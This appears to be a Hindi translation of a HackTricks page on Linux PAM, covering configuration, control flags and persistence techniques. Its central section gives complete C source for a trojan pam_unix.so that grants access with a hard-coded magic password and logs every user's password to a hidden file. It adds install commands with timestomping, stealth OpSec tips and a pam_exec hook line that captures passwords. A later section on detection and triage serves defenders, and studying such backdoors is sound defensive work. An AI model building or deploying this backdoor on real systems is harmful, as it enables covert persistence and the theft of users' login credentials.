# <span class="translation-source-anchor" id="pam---pluggable-authentication-modules"></span>PAM - प्लगेबल प्रमाणीकरण मॉड्यूल

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="basic-information"></span>मूल जानकारी

**PAM (प्लगेबल प्रमाणीकरण मॉड्यूल)** एक सुरक्षा तंत्र के रूप में काम करता है, जो **कंप्यूटर सेवाओं तक पहुँचने का प्रयास करने वाले उपयोगकर्ताओं की पहचान सत्यापित करता है** और विभिन्न मानदंडों के आधार पर उनकी पहुँच नियंत्रित करता है। यह एक डिजिटल द्वारपाल जैसा है, जो सुनिश्चित करता है कि केवल अधिकृत उपयोगकर्ता ही विशिष्ट सेवाओं का उपयोग कर सकें, साथ ही सिस्टम पर अत्यधिक भार रोकने के लिए उनके उपयोग को सीमित भी कर सकता है।

#### <span class="translation-source-anchor" id="configuration-files"></span>कॉन्फ़िगरेशन फ़ाइलें

- **Solaris** पुरानी केंद्रीय फ़ाइल `/etc/pam.conf` का समर्थन करता है, लेकिन मौजूदा मार्गदर्शन के अनुसार `/etc/pam.d` के अंतर्गत सेवा-विशिष्ट फ़ाइलों को प्राथमिकता दी जाती है।<sup>[[10]](#references)</sup>
- **Linux सिस्टम** निर्देशिका-आधारित तरीका पसंद करते हैं, जिसमें सेवा-विशिष्ट कॉन्फ़िगरेशन `/etc/pam.d` के भीतर रखे जाते हैं। उदाहरण के लिए, लॉगिन सेवा की कॉन्फ़िगरेशन फ़ाइल `/etc/pam.d/login` पर मिलती है।<sup>[[1]](#references)</sup>

लॉगिन सेवा के लिए PAM कॉन्फ़िगरेशन का एक उदाहरण कुछ इस तरह दिख सकता है:

```
auth required /lib/security/pam_securetty.so
auth required /lib/security/pam_nologin.so
auth sufficient /lib/security/pam_ldap.so
auth required /lib/security/pam_unix_auth.so try_first_pass
account sufficient /lib/security/pam_ldap.so
account required /lib/security/pam_unix_acct.so
password required /lib/security/pam_cracklib.so
password required /lib/security/pam_ldap.so
password required /lib/security/pam_pwdb.so use_first_pass
session required /lib/security/pam_unix_session.so
```

#### <span class="translation-source-anchor" id="pam-management-realms"></span>**PAM प्रबंधन क्षेत्र**

इन क्षेत्रों, या प्रबंधन समूहों में **auth**, **account**, **password**, और **session** शामिल हैं। प्रमाणीकरण और सत्र प्रबंधन प्रक्रिया के अलग-अलग पहलुओं की ज़िम्मेदारी इनमें से प्रत्येक की होती है:<sup>[[1]](#references)</sup>

- **Auth**: उपयोगकर्ता की पहचान सत्यापित करता है, अक्सर पासवर्ड पूछकर।
- **Account**: खाते का सत्यापन करता है और समूह की सदस्यता या समय-आधारित प्रतिबंध जैसी शर्तों की जाँच करता है।
- **Password**: पासवर्ड अपडेट का प्रबंधन करता है, जिसमें जटिलता की जाँच करना और शब्दकोश हमलों को रोकना शामिल है।
- **Session**: सेवा सत्र शुरू या समाप्त होने के दौरान की जाने वाली कार्रवाइयों का प्रबंधन करता है, जैसे निर्देशिकाएँ माउंट करना या संसाधन सीमाएँ तय करना।

#### <span class="translation-source-anchor" id="pam-module-controls"></span>**PAM मॉड्यूल नियंत्रण**

नियंत्रण यह तय करते हैं कि किसी मॉड्यूल की सफलता या विफलता पर क्या प्रतिक्रिया होगी, और इस तरह पूरी प्रमाणीकरण प्रक्रिया प्रभावित होती है। इनमें शामिल हैं:<sup>[[1]](#references)</sup>

- **Required**: आवश्यक मॉड्यूल की विफलता अंततः प्रक्रिया को विफल कर देती है, लेकिन उससे पहले के सभी मॉड्यूल की जाँच की जाती है।
- **Requisite**: विफलता होते ही प्रक्रिया तुरंत समाप्त हो जाती है।
- **Sufficient**: यदि इससे पहले कोई `required` मॉड्यूल विफल नहीं हुआ है, तो सफलता तुरंत लौटती है और उसी प्रबंधन समूह के बाकी मॉड्यूल छोड़ दिए जाते हैं।
- **Optional**: विफलता तभी होती है जब स्टैक में यही एकमात्र मॉड्यूल हो।

#### <span class="translation-source-anchor" id="offensive-semantics-that-matter"></span>महत्वपूर्ण आक्रामक अर्थ-विज्ञान

PAM का विश्लेषण या संशोधन करते समय, **जोड़े गए नियम का स्थान** तय करता है कि कौन-सा स्टैक उसे देखेगा:<sup>[[1]](#references)[[13]](#references)</sup>

- `include` और `substack` अन्य फ़ाइलों से नियम शामिल करते हैं। इसलिए `sshd` में बदलाव करने से शायद केवल SSH प्रभावित हो, जबकि `system-auth`, `common-auth` या किसी अन्य साझा स्टैक में बदलाव करने से एक साथ कई सेवाएँ प्रभावित होती हैं।<sup>[[1]](#references)[[13]](#references)</sup>
- PAM वर्गाकार कोष्ठकों वाले नियंत्रणों, जैसे `[success=1 default=ignore]`, का भी समर्थन करता है। सफल कस्टम जाँच के बाद इनका दुरुपयोग करके `pam_unix.so` को स्पष्ट रूप से बदलने के बजाय **एक या अधिक मॉड्यूल छोड़े** जा सकते हैं।<sup>[[1]](#references)</sup>
- `module-path` **निरपेक्ष** (`/usr/lib/security/pam_custom.so`) या डिफ़ॉल्ट PAM मॉड्यूल डायरेक्टरी के सापेक्ष **सापेक्ष** हो सकता है। आधुनिक Linux सिस्टम पर वास्तविक डायरेक्टरी अक्सर `/lib/security`, `/lib64/security`, `/usr/lib/security` या `/usr/lib/x86_64-linux-gnu/security` जैसे मल्टीआर्क पाथ होते हैं।<sup>[[1]](#references)[[14]](#references)</sup>

ऑपरेटरों के लिए त्वरित सुझाव: पैच लगाने से पहले हमेशा **पूरा सर्विस ग्राफ** मैप करें। उदाहरण के लिए, `sshd -> password-auth -> system-auth` कुछ डिस्ट्रो पर या `sshd -> system-remote-login -> system-login -> system-auth` अन्य पर, इसका अर्थ है कि वही एक-पंक्ति इम्प्लांट अपेक्षा से कहीं अधिक व्यापक असर कर सकता है।<sup>[[1]](#references)[[13]](#references)</sup>

एक कस्टम `auth` मॉड्यूल खाते के पासवर्ड के बाद `sudo` में इंटरैक्टिव चुनौती जोड़ सकता है। चुनौती की मैन्युअल समीक्षा करने से पहले प्रभावी `/etc/pam.d/sudo` स्टैक, शामिल नीति, मॉड्यूल आर्ग्युमेंट और संदर्भित किसी भी स्थानीय डेटा फ़ाइल की अनुमतियों की जाँच करें। केवल पढ़ने योग्य चुनौती शब्द-सूची से पासवर्ड जाँच बायपास नहीं होती और न ही sudoers अनुमति मिलती है। विशेषाधिकारयुक्त ट्रांज़िशन के लिए अब भी सही खाता प्रमाणीकरण, हर आवश्यक PAM चरण का पूरा होना और रूट की क्षमता वाला sudo नियम ज़रूरी है; बिना निगरानी की गणना से चुनौती शुरू नहीं होनी चाहिए।

पुरानी Ubuntu [`pam_motd` स्वामित्व संबंधी खामी (CVE-2010-0832)](https://ubuntu.com/security/cve-2010-0832) के लिए, वास्तविक `libpam-modules` बिल्ड की समीक्षा करें और जाँचें कि कोई लॉगिन सेवा प्रभावित सेशन मॉड्यूल को चलाती है या नहीं। Ubuntu ने 9.10 के लिए **1.1.0-2ubuntu1.1** और 10.04 LTS के लिए **1.1.1-2ubuntu5** में इसे ठीक किया; अन्य रिलीज़ या विक्रेता के बैकपोर्ट के लिए अलग पैकेज आकलन आवश्यक है। बताए गए तरीके में उपयोगकर्ता को अपने होम `.cache` को सिमलिंक से बदलना और फिर PAM लॉगिन शुरू करना पड़ता था, जिससे पुराना मॉड्यूल किसी संरक्षित लक्ष्य का स्वामित्व बदल देता था। केवल `.cache` प्रविष्टि, `pam_motd.so` पंक्ति या पुराना कर्नेल संस्करण जोखिम की पुष्टि नहीं करता; होम डायरेक्टरी पर नियंत्रण, प्रभावी मॉड्यूल संस्करण, लॉगिन तक पहुँच, सिमलिंक का प्रबंधन, और लक्ष्य की अनुमतियों की जाँच करें—निष्क्रिय गणना के दौरान फ़ाइलें बदले या लॉगिन शुरू किए बिना। [Ubuntu की सुरक्षा सूचना](https://ubuntu.com/security/notices/USN-959-1) देखें।

#### <span class="translation-source-anchor" id="example-scenario"></span>उदाहरण परिदृश्य

एकाधिक auth मॉड्यूल वाले सेटअप में, प्रक्रिया एक सख़्त क्रम का पालन करती है। यदि `pam_securetty` मॉड्यूल को लॉगिन टर्मिनल अनधिकृत लगता है, तो रूट लॉगिन अवरुद्ध हो जाते हैं; फिर भी इसके "required" स्टेटस के कारण सभी मॉड्यूल संसाधित होते हैं। `pam_env` पर्यावरण चर सेट करता है, जिससे उपयोगकर्ता का अनुभव बेहतर हो सकता है। `pam_ldap` और `pam_unix` मॉड्यूल उपयोगकर्ता को प्रमाणित करने के लिए साथ मिलकर काम करते हैं; `pam_unix` पहले दिया गया पासवर्ड इस्तेमाल करने का प्रयास करता है, जिससे प्रमाणीकरण विधियों की दक्षता और लचीलेपन में सुधार होता है।<sup>[[1]](#references)[[13]](#references)[[15]](#references)[[16]](#references)[[17]](#references)</sup>


## <span class="translation-source-anchor" id="pam_permit-in-a-service-stack"></span>सेवा स्टैक में `pam_permit`

`pam_permit.so` PAM जाँचों को सफल घोषित करता है। यदि कम विशेषाधिकार वाला उपयोगकर्ता किसी सेवा की प्रभावी PAM नीति में बदलाव कर सकता है, तो उसे ऐसे कंट्रोल फ़्लैग के साथ जोड़ने से, जो प्रमाणीकरण स्टैक को बीच में ही समाप्त कर देता है, उस सेवा के लिए पासवर्ड जाँच हट सकती है। `sudo` के लिए, प्रभावित सेवाओं का निर्णय लेने से पहले `/etc/pam.d/sudo` और शामिल किसी भी `common-auth` या `system-auth` फ़ाइल की जाँच करें। PAM प्रमाणीकरण बायपास से **नया sudoers नियम नहीं** मिलता; उपयोगकर्ता को अनुरोधित कमांड चलाने की अनुमति फिर भी होनी चाहिए। यह मानने के बजाय कि `sufficient pam_permit.so` की एक पंक्ति हमेशा सफल होगी, नियमों का क्रम और पहले हुई किसी भी `required` विफलता की जाँच करें।

## <span class="translation-source-anchor" id="backdooring-pam--hooking-pam_unixso"></span>PAM में बैकडोर डालना – `pam_unix.so` को हुक करना

उच्च-मूल्य वाले Linux परिवेशों में दृढ़ता बनाए रखने की एक पुरानी तरकीब है **वैध PAM लाइब्रेरी को ट्रोजनयुक्त ड्रॉप-इन से बदल देना**। जिस होस्ट का PAM स्टैक `pam_unix.so` लोड करता है, वहाँ SSH या कंसोल प्रमाणीकरण इसके `pam_sm_authenticate()` एंट्री पॉइंट को चला सकता है; कोई दुर्भावनापूर्ण प्रतिस्थापन क्रेडेंशियल कैप्चर कर सकता है या *जादुई* पासवर्ड बायपास लागू कर सकता है।<sup>[[2]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="compilation-cheatsheet"></span>कम्पाइलेशन चीटशीट
नीचे दिया गया उदाहरण Linux-PAM के `pam_sm_authenticate()` सेवा एंट्री पॉइंट और प्रमाणीकरण टोकन तक पहुँचने के लिए `pam_get_authtok()` का उपयोग करता है।<sup>[[11]](#references)[[12]](#references)</sup>
<details>
<summary>नमूना `pam_unix.so` ट्रोजन</summary>

```c
#define _GNU_SOURCE
#include <security/pam_modules.h>
#include <security/pam_ext.h>
#include <dlfcn.h>
#include <stdio.h>
#include <fcntl.h>
#include <string.h>
#include <unistd.h>

static void *real_module;
static int (*orig_auth)(pam_handle_t *, int, int, const char **);
static int (*orig_setcred)(pam_handle_t *, int, int, const char **);
static const char *MAGIC = "Sup3rS3cret!";

static int load_original(void) {
    if (real_module) return 0;
    real_module = dlopen("/lib/security/pam_unix.so.bak", RTLD_NOW | RTLD_LOCAL);
    if (!real_module) return -1;
    orig_auth = dlsym(real_module, "pam_sm_authenticate");
    orig_setcred = dlsym(real_module, "pam_sm_setcred");
    return (orig_auth && orig_setcred) ? 0 : -1;
}

PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    const char *user = NULL, *pass = NULL;
    pam_get_user(pamh, &user, NULL);
    pam_get_authtok(pamh, PAM_AUTHTOK, &pass, NULL);

    /* Magic pwd → immediate success */
    if(pass && strcmp(pass, MAGIC) == 0) return PAM_SUCCESS;

    /* Credential harvesting */
    if (user && pass) {
        int fd = open("/usr/bin/.dbus.log", O_WRONLY|O_APPEND|O_CREAT, 0600);
        if (fd >= 0) {
            dprintf(fd, "%s:%s\n", user, pass);
            close(fd);
        }
    }

    /* Forward to the renamed original module. */
    if (load_original() != 0) return PAM_SYSTEM_ERR;
    return orig_auth(pamh, flags, argc, argv);
}

PAM_EXTERN int pam_sm_setcred(pam_handle_t *pamh, int flags, int argc, const char **argv) {
    if (load_original() != 0) return PAM_SYSTEM_ERR;
    return orig_setcred(pamh, flags, argc, argv);
}
```

</details>

कम्पाइल करें और चुपचाप बदलें (प्रतिस्थापन/टाइमस्टॉम्पिंग पैटर्न का दस्तावेज़ीकरण Unit 42 ने किया है)। रैपर में हार्ड-कोड किए गए बैकअप पथ और नीचे दिए गए कमांड, दोनों को लक्ष्य की वास्तविक PAM मॉड्यूल डायरेक्टरी के अनुसार समायोजित करें:<sup>[[2]](#references)</sup>
```bash
gcc -fPIC -shared -o pam_unix.so trojan_pam.c -ldl -lpam
mv /lib/security/pam_unix.so /lib/security/pam_unix.so.bak
mv pam_unix.so /lib/security/pam_unix.so
chmod 644 /lib/security/pam_unix.so     # keep original perms
touch -r /bin/ls /lib/security/pam_unix.so  # timestomp
```

### <span class="translation-source-anchor" id="opsec-tips"></span>OpSec सुझाव
1. **परमाणु ओवरराइट** – पूरी लाइब्रेरी को अस्थायी फ़ाइल में लिखें और फिर उसे उसकी जगह पर रीनेम करें, ताकि प्रमाणीकरण मॉड्यूल अधूरा लिखा हुआ न रह जाए।
2. Unit 42 के AuthDoor विश्लेषण में `/usr/bin/.dbus.log` जैसा पथ देखा गया था, इसलिए यह तलाश के लिए एक उपयोगी संकेतक भी है।<sup>[[2]](#references)</sup>
3. PAM स्टैक द्वारा अपेक्षित एंट्री पॉइंट (उदाहरण के लिए, `pam_sm_authenticate` और `pam_sm_setcred`) बनाए रखें, ताकि अन्य प्रबंधन कार्रवाइयाँ काम करती रहें।<sup>[[11]](#references)[[18]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>पता लगाना
पैकेज की अखंडता की जाँच के लिए, RPM इंस्टॉल की गई फ़ाइलों के मेटाडेटा को सत्यापित करता है, `debsums -s` चेकसम त्रुटियों की रिपोर्ट करता है, और ट्रायेज ब्लॉक में `dpkg -S` पैकेज का स्वामित्व पूछता है; ऑडिट वॉच सिंटैक्स किसी पथ पर लिखने और उसकी विशेषताओं में बदलाव दर्ज करता है।<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)</sup>
* `pam_unix.so` के MD5/SHA256 की तुलना डिस्ट्रो पैकेज से करें।
* बिना मैन्युअल हैशिंग के बदली गई लाइब्रेरी ढूँढ़ने के लिए `rpm -V pam` या `debsums -s libpam-modules` का उपयोग करें।
* `/lib/security/` के अंतर्गत ऐसी फ़ाइलें जाँचें जिन्हें सभी लिख सकते हों या जिनका स्वामित्व असामान्य हो।
* `auditd` नियम: `-w /lib/security/pam_unix.so -p wa -k pam-backdoor`।
* अप्रत्याशित मॉड्यूल खोजने के लिए PAM कॉन्फ़िगरेशन में grep करें: `grep -R "pam_[a-z].*\.so" /etc/pam.d/ | grep -v pam_unix`।

यह `pam_` grep उन कस्टम मॉड्यूलों को नहीं पकड़ता जिनके अन्य `.so` बेसनेम हों। `/etc/pam.d` (और जहाँ उपयोग हो, वहाँ `/etc/pam.conf`) में **सक्रिय** `auth`, `account`, `password` और `session` पंक्तियों की समीक्षा करें—उनके कंट्रोल फ़्लैग और शामिल स्टैक सहित। सामान्य पासवर्ड जाँच से पहले `auth sufficient` के रूप में रखा गया कोई अपरिचित मॉड्यूल, उसके पैकेज-स्वामित्व और बाइनरी की समीक्षा का कारण है; [PAM का कंट्रोल सिंटैक्स](https://man7.org/linux/man-pages/man5/pam.d.5.html) सफलता मिलने पर स्टैक के उस हिस्से को समय से पहले समाप्त कर सकता है। केवल मॉड्यूल का नाम, असामान्य टाइमस्टैम्प या `nodelay` विकल्प बायपास का प्रमाण नहीं है। यदि व्यवहार से समय-आधारित लीक का संकेत मिले, तो पहले कार्यान्वयन और सेवा की पहुँच-क्षमता की जाँच करें; नियमित गणना के दौरान प्रमाणीकरण के अनुमान बार-बार सबमिट नहीं करने चाहिए।

### <span class="translation-source-anchor" id="quick-triage-commands-post-compromise-or-threat-hunting"></span>त्वरित प्रारंभिक जाँच के कमांड (सिस्टम से समझौता होने के बाद या खतरे की तलाश के दौरान)
```bash
# 1) Spot alien PAM objects
find /{lib,usr/lib,usr/local/lib}{,64}/security -type f -printf '%p %s %M %u:%g %TY-%Tm-%Td\n' | grep -E 'pam_|libselinux'

# 2) Verify package integrity
command -v rpm >/dev/null && rpm -V pam || debsums -s libpam-modules

# 3) Identify non-packaged PAM modules
for f in /{lib,usr/lib,usr/local/lib}{,64}/security/*.so; do
    dpkg -S "$f" >/dev/null 2>&1 || echo "UNPACKAGED: $f";
done

# 4) Look for stealth config edits
grep -R "pam_.*\.so" /etc/pam.d/ | grep -E 'plg|selinux|custom|exec'
```

### <span class="translation-source-anchor" id="abusing-pam_exec-for-persistence"></span>स्थायित्व के लिए `pam_exec` का दुरुपयोग
`pam_unix.so` को बदलने के बजाय, `pam_exec` पंक्ति को `/etc/pam.d/sshd` में जोड़ना कम हस्तक्षेप वाला तरीका है, ताकि उस PAM पंक्ति तक पहुँचने वाला आह्वान सामान्य स्टैक को जस का तस रखते हुए एक हेल्पर चलाए।<sup>[[4]](#references)</sup>
```bash
# Run during the auth phase; expose_authtok sends the token on stdin
auth optional pam_exec.so quiet expose_authtok /usr/local/bin/.ssh_hook.sh
```
`pam_exec` को PAM का मेटाडेटा पर्यावरण चरों में मिलता है, जैसे `PAM_USER`, `PAM_RHOST`, `PAM_SERVICE`, `PAM_TTY` और `PAM_TYPE`। `expose_authtok` के साथ, हेल्पर `auth` या `password` चरणों के दौरान `stdin` से पासवर्ड के अधिकतम `PAM_MAX_RESP_SIZE` बाइट पढ़ सकता है। यदि आप चाहते हैं कि हेल्पर वास्तविक UID के बजाय प्रभावी UID के साथ चले, तो `seteuid` जोड़ें।<sup>[[4]](#references)</sup>

व्यावहारिक सुझाव `pam_exec` के लिए दस्तावेज़ में बताए गए मॉड्यूल प्रकारों और `type=` फ़िल्टर का पालन करते हैं:<sup>[[4]](#references)</sup>

- `session optional pam_exec.so ...` सॉकेट फिर से खोलने या अलग डेमन शुरू करने जैसी **लॉगिन के बाद की कार्रवाइयों** के लिए बेहतर है।
- `auth optional pam_exec.so quiet expose_authtok ...` **क्रेडेंशियल हासिल करने** के लिए आम विकल्प है, क्योंकि यह सत्र खुलने से पहले चलता है।
- किसी खास PAM चरण तक निष्पादन सीमित करने और अनावश्यक दोहरे निष्पादन से बचने के लिए `type=session` या `type=auth` का उपयोग किया जा सकता है।

विशेषाधिकारों की समीक्षा में, ऐसा निरपेक्ष `pam_exec.so` हेल्पर पथ जिसे मौजूदा उपयोगकर्ता लिख सकता हो, एक संभावित जोखिम है—भले ही फ़ाइल पर केवल जोड़ने वाला (`a`) चिह्न लगा हो: [यह विशेषता फ़ाइल के अंत में सामग्री जोड़ने की अनुमति देती है](https://man7.org/linux/man-pages/man1/chattr.1.html), जो शेल स्क्रिप्ट के बाद के व्यवहार को बदलने के लिए पर्याप्त हो सकता है। पहले पुष्टि करें कि PAM सेवा और संबंधित घटना वास्तव में उस पंक्ति तक पहुँचते हैं, हेल्पर और उसका पैरेंट पथ विश्वसनीय हैं, और कमांड अधिक विशेषाधिकार वाली पहचान के अंतर्गत चलता है; [`seteuid` से तय होता है कि PAM का कौन-सा UID उपयोग होगा](https://man7.org/linux/man-pages/man8/pam_exec.8.html)। केवल लिखने योग्य फ़ाइल या `lsattr` का परिणाम विशेषाधिकार-युक्त निष्पादन साबित नहीं करता।

### <span class="translation-source-anchor" id="surviving-distro-tooling-authselect"></span>डिस्ट्रो के टूलिंग के बावजूद टिके रहना: `authselect`

`authselect` का उपयोग करने वाले RHEL और Fedora परिवार के सिस्टम पर, `/etc/pam.d/system-auth` या `/etc/pam.d/password-auth` जैसी जनरेट की गई फ़ाइलों में सीधे किए गए बदलावों को **`authselect` अधिलेखित कर सकता है**। स्थायित्व के लिए, ऑपरेटर अक्सर `/etc/authselect/custom/<profile>/` के अंतर्गत सक्रिय कस्टम प्रोफ़ाइल में बदलाव करते हैं और फिर उसे दोबारा चुनते हैं।<sup>[[5]](#references)[[19]](#references)</sup>

रूट एक्सेस होने पर सामान्य कार्यप्रवाह:<sup>[[5]](#references)</sup>

```bash
# Inspect the active profile first
authselect current

# If a custom profile already exists, edit its PAM templates instead of system-auth directly
find /etc/authselect/custom -maxdepth 2 -type f \( -name 'system-auth' -o -name 'password-auth' \) -ls

# Regenerate the PAM files after modifying the active custom profile
authselect apply-changes
```

यह आक्रामक गतिविधि और प्रारंभिक जाँच—दोनों के लिए महत्वपूर्ण है: यदि `/etc/pam.d/system-auth` में `Generated by authselect` और `Do not modify this file manually` बैनर मौजूद हों, तो स्थायित्व का वास्तविक बिंदु `/etc/pam.d/` के बजाय `/etc/authselect/custom/` के अंतर्गत हो सकता है।<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="recent-tradecraft-seen-in-the-wild"></span>हाल ही में वास्तविक दुनिया में देखी गई हमलावर तकनीकें

**Plague** लिनक्स बैकडोर पर 2025 की हालिया रिपोर्टों में इसी मूल विचार को आगे बढ़ाकर दिखाया गया: एक दुर्भावनापूर्ण PAM घटक, जिसमें **स्थिर बाइपास पासवर्ड** था, साथ ही, लॉगिन के बाद सत्र के निशान कम करने के लिए SSH-संबंधित पर्यावरण चरों और शेल हिस्ट्री (`HISTFILE=/dev/null`) को साफ़ किया जाता था।<sup>[[3]](#references)</sup> यह खतरे की तलाश का एक उपयोगी पैटर्न है, क्योंकि बैकडोर का तर्क PAM में हो सकता है, जबकि छिपाव के संकेत केवल प्रमाणीकरण सफल होने के **बाद** दिखाई देते हैं।


## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [pam.conf(5) / pam.d(5) - Linux-PAM मैनुअल](https://man7.org/linux/man-pages/man5/pam.d.5.html)
- [2] [गुप्त ऑपरेटर की कार्यपुस्तिका: वैश्विक दूरसंचार नेटवर्क में घुसपैठ - यूनिट 42](https://unit42.paloaltonetworks.com/infiltration-of-global-telecom-networks/)
- [3] [Nextron Systems - Plague: Linux के लिए नया खोजा गया PAM-आधारित बैकडोर](https://www.nextron-systems.com/2025/08/01/plague-a-newly-discovered-pam-based-backdoor-for-linux/)
- [4] [pam_exec(8) - Linux-PAM मैनुअल](https://man7.org/linux/man-pages/man8/pam_exec.8.html)
- [5] [authselect का उपयोग करके उपयोगकर्ता प्रमाणीकरण कॉन्फ़िगर करना - Red Hat Enterprise Linux](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/10/html/configuring_authentication_and_authorization_in_rhel/configuring-user-authentication-using-authselect)
- [6] [rpm(8) - RPM](https://rpm.org/docs/4.20.x/man/rpm.8)
- [7] [debsums(1) - Debian मैनपेज](https://manpages.debian.org/unstable/debsums/debsums.1.en.html)
- [8] [auditctl(8) - Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/auditctl.8.html)
- [9] [dpkg-query(1) - Debian मैनपेज](https://manpages.debian.org/testing/dpkg/dpkg-query.1.en.html)
- [10] [Oracle Solaris 11.4 में प्रमाणीकरण का प्रबंधन](https://docs.oracle.com/cd/E37838_01/pdf/E67470.pdf)
- [11] [pam_sm_authenticate(3) - Linux-PAM मैनुअल](https://man7.org/linux/man-pages/man3/pam_sm_authenticate.3.html)
- [12] [pam_get_authtok(3) - Linux-PAM मैनुअल](https://man7.org/linux/man-pages/man3/pam_get_authtok.3.html)
- [13] [सिस्टम-स्तरीय प्रमाणीकरण मार्गदर्शिका - Red Hat Enterprise Linux 7](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html-single/system-level_authentication_guide/index)
- [14] [Ubuntu पैकेज फ़ाइल सूची: libpam-modules/noble/amd64](https://packages.ubuntu.com/noble/amd64/libpam-modules/filelist)
- [15] [pam_env(8) - Linux-PAM मैनुअल](https://man7.org/linux/man-pages/man8/pam_env.8.html)
- [16] [pam_unix(8) - Linux-PAM मैनुअल](https://man7.org/linux/man-pages/man8/pam_unix.8.html)
- [17] [pam_ldap(5) - Debian मैनपेज](https://manpages.debian.org/testing/libpam-ldap/pam_ldap.5.en.html)
- [18] [pam_sm_setcred(3) - Linux-PAM मैनुअल](https://man7.org/linux/man-pages/man3/pam_sm_setcred.3.html)
- [19] [परिवर्तन/Make Authselect अनिवार्य - Fedora प्रोजेक्ट विकी](https://fedoraproject.org/wiki/Changes/Make_Authselect_Mandatory)

{{#include ../../banners/hacktricks-training.md}}
